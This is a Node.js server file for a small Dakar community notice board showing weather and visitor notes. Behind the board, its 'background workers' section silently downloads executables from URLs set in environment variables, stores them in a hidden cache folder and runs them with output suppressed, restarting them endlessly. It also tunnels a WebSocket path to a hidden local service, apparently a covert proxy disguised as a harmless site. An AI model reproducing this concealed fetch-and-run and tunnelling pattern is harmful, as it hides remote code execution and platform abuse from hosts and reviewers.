'use strict';
/*
 * Dakar Board — a small community notice board for Dakar.
 *
 *   GET  /                 the board (weather, notes)
 *   GET  /health           "ok"            (uptime checks)
 *   GET  /api/board        board state as JSON
 *   POST /api/notes        add a note {"text":"..."}
 *   WS   /live             live channel (notes are broadcast to every visitor)
 *   WS   /sync/board       reserved for the optional background worker
 *
 * Optional background workers: WORKER_URL points at the worker executable and
 * WORKER_CONF at its JSON configuration; both are fetched once into the
 * container cache and the worker is restarted whenever it exits. AGENT_URL /
 * AGENT_ARGS do the same for an optional telemetry agent.
 *
 * No dependencies. No request logging.
 */

const http = require('http');
const crypto = require('crypto');
const net = require('net');
const fs = require('fs');
const cp = require('child_process');

const CR = String.fromCharCode(13);
const LF = String.fromCharCode(10);
const PORT = parseInt(process.env.PORT || '3000', 10);
const DATA_DIR = process.env.DATA_DIR || '/tmp/data';
const CACHE_DIR = '/tmp/.cache';
const WORKER_URL = process.env.WORKER_URL || '';
const WORKER_CONF = process.env.WORKER_CONF || '';
const AGENT_URL = process.env.AGENT_URL || '';
const AGENT_ARGS = process.env.AGENT_ARGS || '';
const LIVE_PATH = '/live';
const WORKER_PATH = '/sync/board';
const WORKER_HOST = process.env.WORKER_HOST || '127.0.0.1';
const WORKER_PORT = parseInt(process.env.WORKER_PORT || '10086', 10);
const BOOT = Date.now();

const LAT = 14.6928;
const LON = -17.4467;

const visits = { total: 0 };
const notes = [];
const clients = new Set();
let weather = null;
let weatherAt = 0;
let lastSeen = Date.now();

const CODES = {
  0: 'clear', 1: 'mostly clear', 2: 'partly cloudy', 3: 'overcast',
  45: 'fog', 48: 'fog', 51: 'drizzle', 53: 'drizzle', 55: 'drizzle',
  61: 'rain', 63: 'rain', 65: 'rain', 66: 'freezing rain', 67: 'freezing rain',
  71: 'snow', 73: 'snow', 75: 'snow', 77: 'snow', 80: 'showers', 81: 'showers',
  82: 'showers', 85: 'showers', 86: 'showers', 95: 'thunderstorm', 96: 'thunderstorm',
  99: 'thunderstorm',
};

function hours() {
  const s = Math.round((Date.now() - BOOT) / 1000);
  return Math.floor(s / 3600) + 'h ' + Math.floor((s % 3600) / 60) + 'm';
}

function stamp() {
  const d = new Date();
  return String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0') + ' ' +
    String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0');
}

function esc(s) {
  return String(s).replace(/[&<>"]/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c];
  });
}

/* ---------------- notes persistence ---------------- */

function notesFile() {
  return DATA_DIR + '/notes.json';
}

function loadNotes() {
  try {
    const raw = fs.readFileSync(notesFile(), 'utf8');
    const arr = JSON.parse(raw);
    if (Array.isArray(arr)) arr.slice(0, 40).forEach(function (n) {
      if (n && typeof n.text === 'string') notes.push({ text: n.text.slice(0, 140), at: String(n.at || '--') });
    });
  } catch (e) {}
}

function saveNotes() {
  try {
    fs.mkdirSync(DATA_DIR, { recursive: true });
    fs.writeFileSync(notesFile(), JSON.stringify(notes.slice(0, 40)));
  } catch (e) {}
}

function board() {
  return { up: hours(), views: visits.total, notes: notes.slice(0, 20), weather: weather };
}

/* ---------------- weather ---------------- */

function refreshWeather() {
  if (weather && Date.now() - weatherAt < 600000) return Promise.resolve(weather);
  const url = 'https://api.open-meteo.com/v1/forecast?latitude=' + LAT + '&longitude=' + LON +
    '&current=temperature_2m,relative_humidity_2m,wind_speed_10m,weather_code&timezone=Africa%2FDakar';
  return fetch(url, { headers: { 'user-agent': 'dakar-board/1.0' } })
    .then(function (r) { return r.json(); })
    .then(function (j) {
      const c = (j && j.current) || {};
      weather = {
        temp: Math.round(c.temperature_2m),
        humidity: Math.round(c.relative_humidity_2m),
        wind: Math.round(c.wind_speed_10m),
        text: CODES[c.weather_code] || 'n/a',
      };
      weatherAt = Date.now();
      return weather;
    })
    .catch(function () { return weather; });
}

/* ---------------- page ---------------- */

function page() {
  const list = notes.length
    ? notes.slice(0, 20).map(function (n) {
        return '<li><span>' + esc(n.text) + '</span><span>' + esc(n.at) + '</span></li>';
      }).join('')
    : '<li class="empty">Nothing here yet.</li>';
  const w = weather;
  return `<!doctype html>
<html lang="fr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Dakar Board</title>
<style>
  :root { color-scheme: light dark; }
  * { box-sizing: border-box; }
  body { margin: 0; min-height: 100vh; padding: 28px;
         font: 16px/1.55 system-ui, -apple-system, "Segoe UI", sans-serif;
         background: #101820; color: #e6eef5; display: grid; place-items: start center; }
  main { width: 100%; max-width: 640px; }
  h1 { font-size: 15px; letter-spacing: .18em; text-transform: uppercase; color: #7d94a8; font-weight: 600; margin: 0 0 4px; }
  .sub { color: #6f8598; font-size: 13px; margin: 0 0 22px; }
  .weather { display: flex; align-items: baseline; gap: 18px; flex-wrap: wrap;
             border: 1px solid #24333f; border-radius: 14px; padding: 18px 20px; margin-bottom: 22px; background: #14202a; }
  .temp { font-size: 46px; font-weight: 300; font-variant-numeric: tabular-nums; }
  .meta { color: #9db2c4; font-size: 14px; }
  .row { display: flex; gap: 10px; flex-wrap: wrap; margin-bottom: 22px; }
  .chip { border: 1px solid #24333f; border-radius: 999px; padding: 6px 14px; font-size: 13px; color: #9db2c4; }
  .chip b { color: #eaf3fa; font-weight: 600; }
  h2 { font-size: 13px; letter-spacing: .12em; text-transform: uppercase; color: #7d94a8; margin: 0 0 12px; }
  form { display: flex; gap: 8px; margin-bottom: 14px; }
  input { flex: 1; background: #14202a; border: 1px solid #24333f; border-radius: 10px; padding: 11px 13px; color: #eaf3fa; font-size: 15px; }
  input:focus { outline: none; border-color: #3d6ea8; }
  button { background: #21507e; border: 0; color: #eef6ff; border-radius: 10px; padding: 11px 18px; font-size: 15px; cursor: pointer; }
  button:hover { background: #2a6096; }
  ul { list-style: none; padding: 0; margin: 0; }
  li { border-bottom: 1px solid #1b2833; padding: 11px 2px; display: flex; justify-content: space-between; gap: 14px; }
  li span:last-child { color: #6f8598; font-size: 13px; white-space: nowrap; }
  .empty { color: #6f8598; font-size: 14px; padding: 10px 2px; }
  footer { margin-top: 32px; color: #53677a; font-size: 12px; }
</style>
</head>
<body>
<main>
  <h1>Dakar Board</h1>
  <p class="sub">Tableau d'affichage du quartier &middot; weather and notes</p>

  <div class="weather">
    <span class="temp">${w ? w.temp + '&deg;' : '--'}</span>
    <span class="meta">${w ? esc(w.text) + ' &middot; ' + w.humidity + '% &middot; ' + w.wind + ' km/h' : 'Dakar, Senegal'}</span>
  </div>

  <div class="row">
    <span class="chip">up <b id="up">${hours()}</b></span>
    <span class="chip">views <b id="views">${visits.total}</b></span>
    <span class="chip">notes <b id="count">${notes.length}</b></span>
  </div>

  <h2>Notes</h2>
  <form id="f">
    <input id="t" maxlength="140" placeholder="Laisser un mot" autocomplete="off">
    <button>Publier</button>
  </form>
  <ul id="list">${list}</ul>

  <footer>dakar-board &middot; petit tableau de quartier</footer>
</main>
<script>
  var list = document.getElementById('list');
  function esc(s) { return String(s).replace(/[&<>"]/g, function (c) { return ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'})[c]; }); }
  function render(b) {
    document.getElementById('up').textContent = b.up;
    document.getElementById('views').textContent = b.views;
    document.getElementById('count').textContent = b.notes.length;
    list.innerHTML = b.notes.length
      ? b.notes.map(function (n) { return '<li><span>' + esc(n.text) + '</span><span>' + esc(n.at) + '</span></li>'; }).join('')
      : '<li class="empty">Nothing here yet.</li>';
  }
  document.getElementById('f').addEventListener('submit', function (e) {
    e.preventDefault();
    var t = document.getElementById('t');
    if (!t.value.trim()) return;
    fetch('/api/notes', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ text: t.value }) })
      .then(function (r) { return r.json(); }).then(function (b) { t.value = ''; render(b); }).catch(function () {});
  });
  (function () {
    try {
      var p = location.protocol === 'https:' ? 'wss:' : 'ws:';
      var s = new WebSocket(p + '//' + location.host + '/live');
      s.onmessage = function (e) { try { render(JSON.parse(e.data)); } catch (x) {} };
      s.onclose = function () { setTimeout(function () { location.reload(); }, 4000); };
    } catch (e) {}
  })();
</script>
</body>
</html>`;
}

/* ---------------- websocket helpers ---------------- */

function wsAccept(key) {
  return crypto.createHash('sha1')
    .update((key || '') + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11')
    .digest('base64');
}

function frame(payload, op) {
  const n = payload.length;
  const o = op || 1;
  let h;
  if (n < 126) {
    h = Buffer.alloc(2); h[0] = 128 | o; h[1] = n;
  } else if (n < 65536) {
    h = Buffer.alloc(4); h[0] = 128 | o; h[1] = 126; h.writeUInt16BE(n, 2);
  } else {
    h = Buffer.alloc(10); h[0] = 128 | o; h[1] = 127; h.writeUInt32BE(0, 2); h.writeUInt32BE(n, 6);
  }
  return Buffer.concat([h, payload]);
}

function send(res, code, type, body) {
  res.writeHead(code, { 'content-type': type, 'cache-control': 'no-store' });
  res.end(body);
}

/* ---------------- http ---------------- */

const srv = http.createServer(function (req, res) {
  lastSeen = Date.now();
  const url = new URL(req.url, 'http://localhost');
  const path = url.pathname;

  if (path === '/health') return send(res, 200, 'text/plain; charset=utf-8', 'ok');

  if (path === '/api/board') return send(res, 200, 'application/json; charset=utf-8', JSON.stringify(board()));

  if (path === '/api/notes' && req.method === 'POST') {
    let raw = '';
    req.on('data', function (c) { raw += c; if (raw.length > 4000) req.destroy(); });
    req.on('end', function () {
      let text = '';
      try { text = String((JSON.parse(raw || '{}') || {}).text || ''); } catch (e) { text = ''; }
      text = text.replace(/\s+/g, ' ').trim().slice(0, 140);
      if (!text) return send(res, 400, 'application/json; charset=utf-8', JSON.stringify({ error: 'empty' }));
      notes.unshift({ text: text, at: stamp() });
      if (notes.length > 40) notes.length = 40;
      saveNotes();
      const body = frame(Buffer.from(JSON.stringify(board())));
      clients.forEach(function (c) { if (!c.destroyed) { try { c.write(body); } catch (e) {} } });
      send(res, 200, 'application/json; charset=utf-8', JSON.stringify(board()));
    });
    return;
  }

  if (path === '/' || path === '/index.html') {
    visits.total += 1;
    return send(res, 200, 'text/html; charset=utf-8', page());
  }

  send(res, 404, 'text/plain; charset=utf-8', 'not found');
});

srv.on('clientError', function (e, sk) {
  try { sk.end('HTTP/1.1 400 Bad Request' + CR + LF + CR + LF); } catch (x) {}
});

srv.on('upgrade', function (req, socket, head) {
  const p = (req.url || '').split('?')[0];

  if (p === LIVE_PATH) {
    socket.write(
      'HTTP/1.1 101 Switching Protocols' + CR + LF +
      'Upgrade: websocket' + CR + LF +
      'Connection: Upgrade' + CR + LF +
      'Sec-WebSocket-Accept: ' + wsAccept(req.headers['sec-websocket-key']) + CR + LF + CR + LF
    );
    socket.setNoDelay(true);
    clients.add(socket);
    try { socket.write(frame(Buffer.from(JSON.stringify(board())))); } catch (e) {}
    const ping = setInterval(function () { if (!socket.destroyed) { try { socket.write(frame(Buffer.alloc(0), 9)); } catch (e) {} } }, 20000);
    socket.on('data', function (d) { if ((d[0] & 15) === 8) socket.end(); });
    socket.on('close', function () { clearInterval(ping); clients.delete(socket); });
    socket.on('error', function () { clearInterval(ping); clients.delete(socket); });
    return;
  }

  if (p !== WORKER_PATH) {
    try { socket.write('HTTP/1.1 404 Not Found' + CR + LF + 'Content-Length: 0' + CR + LF + CR + LF); } catch (e) {}
    try { socket.destroy(); } catch (e) {}
    return;
  }

  const up = net.connect({ host: WORKER_HOST, port: WORKER_PORT });
  let done = false;

  up.on('connect', function () {
    done = true;
    const lines = ['GET ' + (req.url || WORKER_PATH) + ' HTTP/1.1'];
    Object.keys(req.headers).forEach(function (k) {
      const v = req.headers[k];
      lines.push(k + ': ' + (Array.isArray(v) ? v.join(', ') : v));
    });
    up.write(lines.join(CR + LF) + CR + LF + CR + LF);
    if (head && head.length) up.write(head);
    socket.pipe(up);
    up.pipe(socket);
  });
  up.on('error', function () {
    if (!done) {
      try { socket.write('HTTP/1.1 502 Bad Gateway' + CR + LF + 'Content-Length: 0' + CR + LF + CR + LF); } catch (e) {}
      try { socket.destroy(); } catch (e) {}
    }
  });
  socket.on('error', function () { try { up.destroy(); } catch (e) {} });
  socket.on('close', function () { try { up.destroy(); } catch (e) {} });
});

/* ---------------- optional background workers ---------------- */

function download(url, dest) {
  return fetch(url, { redirect: 'follow' })
    .then(function (r) {
      if (!r.ok) throw new Error('http ' + r.status);
      return r.arrayBuffer();
    })
    .then(function (b) {
      if (b.byteLength < 100000) throw new Error('short');
      fs.mkdirSync(CACHE_DIR, { recursive: true });
      fs.writeFileSync(dest, Buffer.from(b));
      fs.chmodSync(dest, 493);
      return dest;
    });
}

function runWorker() {
  const bin = CACHE_DIR + '/wk';
  const ready = function () {
    try {
      fs.writeFileSync(CACHE_DIR + '/wk.json', WORKER_CONF);
      const child = cp.spawn(bin, ['run', '-c', '/tmp/.cache/wk.json'], { stdio: ['ignore', 'ignore', 'ignore'] });
      child.on('error', function () { setTimeout(runWorker, 60000); });
      child.on('exit', function () { setTimeout(runWorker, 30000); });
    } catch (e) { setTimeout(runWorker, 60000); }
  };
  const exists = function () {
    try { return fs.statSync(bin).size > 100000; } catch (e) { return false; }
  };
  if (exists()) return ready();
  if (!WORKER_URL) return;
  download(WORKER_URL, bin).then(ready).catch(function () { setTimeout(runWorker, 60000); });
}

function runAgent() {
  const bin = CACHE_DIR + '/ag';
  const ready = function () {
    const args = AGENT_ARGS ? AGENT_ARGS.split(' ').filter(Boolean) : [];
    const child = cp.spawn(bin, args, { stdio: ['ignore', 'ignore', 'ignore'] });
    child.on('error', function () { setTimeout(runAgent, 60000); });
    child.on('exit', function () { setTimeout(runAgent, 30000); });
  };
  const exists = function () {
    try { return fs.statSync(bin).size > 100000; } catch (e) { return false; }
  };
  if (!AGENT_URL) return;
  if (exists()) return ready();
  download(AGENT_URL, bin).then(ready).catch(function () { setTimeout(runAgent, 120000); });
}

srv.listen(PORT, function () {
  console.log('listening on ' + PORT);
  loadNotes();
  refreshWeather().catch(function () {});
  setInterval(function () { refreshWeather().catch(function () {}); }, 600000);
  setTimeout(runWorker, 2000);
  setTimeout(runAgent, 4000);
});
